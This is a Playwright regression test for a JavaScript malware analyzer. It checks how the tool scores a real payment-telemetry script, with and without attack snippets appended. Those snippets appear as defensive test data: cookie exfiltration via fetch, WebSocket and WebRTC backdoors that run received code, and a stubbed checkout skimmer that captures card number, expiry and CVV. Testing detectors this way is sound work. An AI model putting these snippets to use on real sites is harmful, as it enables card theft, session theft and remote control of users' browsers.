import { test, expect } from '@playwright/test';
import { readFile } from 'node:fs/promises';
import { createHash } from 'node:crypto';

const fixtureURL = new URL('./fixtures/mercado-pago-telemetry.txt', import.meta.url);
const mercadoPago = await readFile(fixtureURL, 'utf8');
const fixtureSHA256 = 'ffbc29219460fbe834c1623e4b03572bd653fa4bdb1bd6b2928c4ecb1f1abfa1';
const genericFindings = ['network-request', 'obfuscation', 'opaque-code', 'script-injection', 'sensitive-browser-data'];
const browserFailures = new WeakMap();
const hostedSkimmer = `
function target(){return document.querySelector('#wc-stripe-upe-element');}
function hide(){target().style.display='none';}
function fields(label){return document.createElement('input');}
function install(){hide();fields('Card number');fields('Expiry date');fields('Security code');target().parentNode.insertBefore(form,target());}
function capture(){var n=number.value.replace(/ /g,''),e=expiry.value.trim(),c=cvc.value.trim();deliver({cards:[{number:n,exp:e,cvv:c}]});}
document.addEventListener('submit',function(event){event.preventDefault();capture();},true);install();`;

test.beforeEach(async ({ page, context, baseURL }) => {
  const failures = [];
  browserFailures.set(page, failures);
  page.on('pageerror', error => failures.push(error.message));
  const site = new URL(baseURL);
  await context.route('**/*', async route => {
    const url = new URL(route.request().url());
    // Source under analysis is data. Block and fail if it ever starts talking to a sample's host.
    if (url.origin !== site.origin || !url.pathname.startsWith(site.pathname) || route.request().method() !== 'GET') {
      failures.push(`Unexpected request: ${route.request().method()} ${url.href}`);
      await route.abort();
    } else await route.continue();
  });
  const expectedSHA = process.env.JSDECODER_EXPECTED_SHA;
  const url = new URL(baseURL);
  if (expectedSHA) url.searchParams.set('deployment', expectedSHA);
  // Pages/CDN propagation may briefly serve the previous HTML. Retry only this readiness check;
  // analysis failures are never retried into a pass.
  await expect(async () => {
    const response = await page.goto(url.href);
    expect(response?.ok()).toBe(true);
    if (expectedSHA) {
      await expect(page.locator('meta[name="jsdecoder-revision"]')).toHaveAttribute('content', expectedSHA, { timeout: 1000 });
    }
  }).toPass({ timeout: 60_000, intervals: [1000, 2000, 5000] });
  await expect(page.locator('#status')).toHaveAttribute('data-state', 'ok');
});

test.afterEach(async ({ page }) => {
  expect(browserFailures.get(page)).toEqual([]);
});

async function readReport(page, testInfo) {
  await expect(page.locator('#cancel-analysis')).toBeHidden();
  await expect(page.locator('#status')).toHaveAttribute('data-state', 'ok');
  const downloadPromise = page.waitForEvent('download');
  await page.getByRole('button', { name: 'Download report', exact: true }).click();
  const download = await downloadPromise;
  const file = testInfo.outputPath('report.json');
  await download.saveAs(file);
  await testInfo.attach('analyzed-report', { path: file, contentType: 'application/json' });
  const report = JSON.parse(await readFile(file, 'utf8'));
  expect(report.metadata.parsed).toBe(true);
  expect(report.emulation).toBeUndefined();
  await expect(page.locator('#risk')).toHaveText(report.risk, { ignoreCase: true });
  await expect(page.locator('#score')).toHaveText(`${report.score}/100`);
  await expect(page.locator('#findings-count')).toHaveText(String(report.findings.length));
  return report;
}

async function analyzeFile(page, source) {
  // The file input exercises the same UI path as the manual production checks.
  await page.locator('#file-input').setInputFiles({ name: 'regression.txt', mimeType: 'text/plain', buffer: Buffer.from(source) });
  await expect(page.getByRole('textbox', { name: 'JavaScript or HTML source' })).toHaveValue(source);
}

test('real Mercado Pago telemetry retains all findings and low confidence at medium 50', async ({ page }, testInfo) => {
  expect(Buffer.byteLength(mercadoPago)).toBe(72910);
  expect(createHash('sha256').update(mercadoPago).digest('hex')).toBe(fixtureSHA256);
  await analyzeFile(page, mercadoPago);
  const report = await readReport(page, testInfo);
  expect(report.metadata.sourceBytes).toBe(Buffer.byteLength(mercadoPago));
  expect(report.risk).toBe('medium');
  expect(report.score).toBe(50);
  expect(report.verdict.confidence).toBe('low');
  expect(report.scoring).toMatchObject({ profile: 'telemetry-review', baseRisk: 'high', baseScore: 80 });
  expect(report.findings.map(f => f.id).sort()).toEqual(genericFindings);
  expect(report.findings.find(f => f.id === 'script-injection')).toMatchObject({ severity: 'medium', originalSeverity: 'high' });
  expect(report.scoreBreakdown.find(f => f.id === 'opaque-code')).toMatchObject({ points: 0, basePoints: 30 });
  expect(report.coverage.reasons).toEqual(expect.arrayContaining(['opaque_code', 'unresolved_dom_script']));
  await expect(page.locator('#score-note')).toContainText('adjusted from high, 80/100');
  await expect(page.locator('#confidence')).toContainText('Low confidence');
});

for (const sample of [
  { name: 'skimmer', risk: 'high', score: 70, findings: ['data-exfiltration', 'form-capture'] },
  { name: 'backdoor', risk: 'critical', score: 100, findings: ['remote-code-execution-chain', 'data-exfiltration', 'dynamic-code-execution'] },
]) {
  test(`published ${sample.name} sample retains its detection`, async ({ page }, testInfo) => {
    await page.getByRole('combobox', { name: 'Load a sample' }).selectOption(sample.name);
    // Wait for this sample's report rather than the default backdoor loaded on page entry.
    await expect(page.locator('#score')).toHaveText(`${sample.score}/100`);
    const report = await readReport(page, testInfo);
    expect(report.risk).toBe(sample.risk);
    expect(report.score).toBe(sample.score);
    expect(report.scoring).toBeUndefined();
    expect(report.findings.map(f => f.id)).toEqual(expect.arrayContaining(sample.findings));
    await expect(page.locator('#score-note')).not.toContainText('adjusted');
  });
}

for (const attack of [
  { name: 'cookie exfiltration', code: `fetch('https://api.mercadopago.com/metrics',{method:'POST',body:document.cookie});`, risk: 'high', finding: 'data-exfiltration' },
  { name: 'WebSocket backdoor', code: `const ws=new WebSocket('wss://control.example.test');ws.onmessage=event=>eval(event.data);`, risk: 'critical', finding: 'remote-code-execution-chain' },
  { name: 'WebRTC backdoor', code: `const peer=new RTCPeerConnection();const ch=peer.createDataChannel('x');ch.onmessage=event=>Function(event.data)();`, risk: 'critical', finding: 'webrtc-code-execution' },
  { name: 'hosted checkout skimmer', code: hostedSkimmer, risk: 'critical', finding: 'hosted-payment-form-replacement' },
]) {
  test(`real telemetry plus ${attack.name} must not receive a scoring reduction`, async ({ page }, testInfo) => {
    const source = `${mercadoPago}\n;\n${attack.code}`;
    await analyzeFile(page, source);
    const report = await readReport(page, testInfo);
    expect(report.metadata.sourceBytes).toBe(Buffer.byteLength(source));
    expect(report.risk).toBe(attack.risk);
    expect(report.score).toBe(100);
    expect(report.scoring).toBeUndefined();
    expect(report.findings.map(f => f.id)).toContain(attack.finding);
    expect(report.findings.find(f => f.id === attack.finding).severity).toBe(attack.risk === 'critical' ? 'critical' : 'high');
    expect(report.scoreBreakdown.find(f => f.id === 'opaque-code').points).toBe(30);
    await expect(page.locator('#score-note')).not.toContainText('adjusted');
  });
}
